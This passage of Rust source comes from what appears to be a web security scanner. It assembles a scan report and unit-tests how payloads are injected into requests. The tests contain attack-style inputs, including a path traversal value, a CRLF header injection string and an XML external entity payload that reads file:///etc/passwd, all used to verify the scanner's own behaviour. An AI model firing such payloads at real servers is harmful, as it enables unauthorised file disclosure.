            finished.retain(|index| unsure.iter().all(|(request, _)| request != index));
            for waited in &mut waiting {
                waited.watch.missed.get_or_insert(reason);
            }
        }
    }
    report.items_done = finished.len();

    // No callback came for what is still waiting.
    for waited in waiting.into_iter().filter(|waited| !waited.answered) {
        let mut late = RequestTries::new(&requests[waited.request], &run, &identities);
        late.base = Some(waited.base);
        late.role = waited.role;
        late.refusal = waited.refusal;
        let mut watch = waited.watch;
        if control.is_stopped() {
            watch.missed = Some(UntestedReason::Stopped);
        }
        late.clean(Some(&waited.point), CheckId::OutOfBand.slug(), &watch);
        write(&mut late, ctx.store, &mut unwritten);
    }
    // One that came since the last look is late.
    if let Some(run) = waits {
        drop(run);
        settle_callbacks(ctx.store, ctx.bus);
    }

    report.requests_sent = scan.sent;
    report.ending = scan.ending();
    let unsent = match (unsent.warning(), &scan.signed_out) {
        (warning, None) => warning,
        (None, Some(why)) => Some(why.clone()),
        (Some(warning), Some(why)) => Some(format!("{why}. {warning}")),
    };
    report.warning = match (unsent, unwritten) {
        (warning, None) => warning,
        (warning, Some(why)) => {
            let lost = format!("What was tried could not be recorded: {why}");
            Some(warning.map_or_else(|| lost.clone(), |w| format!("{w} {lost}")))
        }
    };
    if let Some(because) = scan.stopped_because() {
        report.warning = Some(match report.warning.take() {
            Some(warning) => format!("{because}. {warning}"),
            None => because,
        });
    }
    if let Some(why) = unheard {
        let why = format!("Out-of-band checks were not tested to the end: {why}.");
        report.warning = Some(match report.warning.take() {
            Some(warning) => format!("{why} {warning}"),
            None => why,
        });
    }
    if !refused_places.is_empty() {
        let refused = refused_places.join(" ");
        report.warning = Some(match report.warning.take() {
            Some(warning) => format!("{refused} {warning}"),
            None => refused,
        });
    }
    on_event(AuditEvent::Progress {
        requests_sent: scan.sent,
    });
    report
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn only_unproven_low_alerts_are_folded() -> Result<(), Box<dyn std::error::Error>> {
        let store = WorkspaceStore::open_in_memory()?;
        let mut noise = Noise {
            max: 1,
            seen: BTreeMap::new(),
        };
        let issue = |confidence, path: &str| {
            let request = req("GET", &format!("http://a.test/{path}?next=x"), &[], "");
            AuditIssue::new(
                CheckId::OpenRedirect,
                &request,
                InsertionPoint {
                    kind: InsertionKind::Query,
                    name: "next".into(),
                    base_value: "x".into(),
                    position: 0,
                },
                Found {
                    confidence,
                    payload: String::new(),
                    evidence: Vec::new(),
                    detail: String::new(),
                    exchanges: Vec::new(),
                },
            )
        };
        assert!(noise.folds(&store, &issue(Confidence::Firm, "a")).is_none());
        assert!(noise.folds(&store, &issue(Confidence::Firm, "b")).is_some());
        assert!(
            noise
                .folds(&store, &issue(Confidence::Certain, "c"))
                .is_none()
        );
        let mut graver = issue(Confidence::Firm, "d");
        graver.severity = "medium".into();
        assert!(noise.folds(&store, &graver).is_none());
        Ok(())
    }

    fn req(method: &str, url: &str, headers: &[(&str, &str)], body: &str) -> AuditRequest {
        AuditRequest {
            method: method.into(),
            url: url.into(),
            headers: headers
                .iter()
                .map(|(k, v)| ((*k).to_string(), (*v).to_string()))
                .collect(),
            body: body.into(),
        }
    }

    #[test]
    fn inject_places_values_only_at_the_chosen_point() {
        let r = req(
            "POST",
            "http://t/a/b?x=1&y=2",
            &[("Cookie", "s=1; t=2")],
            "u=alice&p=secret",
        );
        let points = insertion_points(&r, &[], 100);
        let find = |kind: InsertionKind, name: &str| {
            points
                .iter()
                .find(|p| p.kind == kind && p.name == name)
                .cloned()
                .unwrap_or_else(|| unreachable!("point {name} exists"))
        };
        let q =
            inject(&r, &find(InsertionKind::Query, "y"), "a'b&c").unwrap_or_else(|| unreachable!());
        assert_eq!(q.url, "http://t/a/b?x=1&y=a%27b%26c");
        let f =
            inject(&r, &find(InsertionKind::Form, "p"), "x y").unwrap_or_else(|| unreachable!());
        assert_eq!(f.body, b"u=alice&p=x+y");
        let c =
            inject(&r, &find(InsertionKind::Cookie, "t"), "v;w").unwrap_or_else(|| unreachable!());
        assert_eq!(c.headers.get("Cookie"), Some("s=1; t=v%3Bw"));
        let s = inject(&r, &find(InsertionKind::PathSegment, "path[1]"), "../etc")
            .unwrap_or_else(|| unreachable!());
        assert_eq!(s.url, "http://t/..%2Fetc/b?x=1&y=2");
        let header = InsertionPoint {
            kind: InsertionKind::Header,
            name: "Referer".into(),
            base_value: String::new(),
            position: 0,
        };
        assert!(inject(&r, &header, "a\r\nb").is_none());
    }

    #[test]
    fn xml_entity_is_declared_after_the_prolog() {
        let r = req(
            "POST",
            "http://t/x",
            &[("Content-Type", "text/xml")],
            "<?xml version=\"1.0\"?><a><b>hi</b></a>",
        );
        let points = insertion_points(&r, &[], 100);
        let xml = points
            .iter()
            .find(|p| p.kind == InsertionKind::Xml)
            .cloned()
            .unwrap_or_else(|| unreachable!());
        assert_eq!(xml.base_value, "hi");
        assert_eq!(
            with_external_entity(&r, &xml, "file:///etc/passwd")
                .map(|out| String::from_utf8_lossy(&out.body).into_owned())
                .as_deref(),
            Some(
                "<?xml version=\"1.0\"?><!DOCTYPE x [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><a><b>&x;</b></a>"
            )
        );
    }

    #[test]
    fn script_context_requires_an_open_script_block() {
        assert!(script_context("<script>var a='X';", "X"));
        assert!(!script_context("<script></script><p>X</p>", "X"));
        assert!(!script_context("<p>X</p>", "X"));
    }
}
